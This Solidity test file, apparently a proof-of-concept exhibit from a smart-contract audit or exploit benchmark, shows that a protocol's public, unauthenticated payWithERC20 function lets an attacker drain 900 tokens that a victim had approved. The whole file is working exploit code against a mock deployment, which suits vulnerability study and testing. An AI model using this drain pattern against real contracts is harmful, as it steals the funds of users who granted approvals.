// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L07b1_r4 is ExhibitHarness {
    address constant VICTIM = address(0xB0B1);
    address constant ATTACKER = address(0xA77AC4);
    address constant FEE = address(0xFEE);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal owner configuration: standard payment token + cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);

        // Victim normal setup: mint and approve the protocol for normal agent creation
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim performs a normal paid flow (uses part of the approval)
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "prop", address(0), "url", address(mockToken)
        );

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Attack: payWithERC20 is public and unauthenticated; anyone can pull
        // from any address that approved the protocol.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 900e18, VICTIM, ATTACKER);

        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        assertEq(victimBefore - victimAfter, 900e18, "victim not drained");
        assertEq(attackerAfter - attackerBefore, 900e18, "attacker not enriched");
    }
}
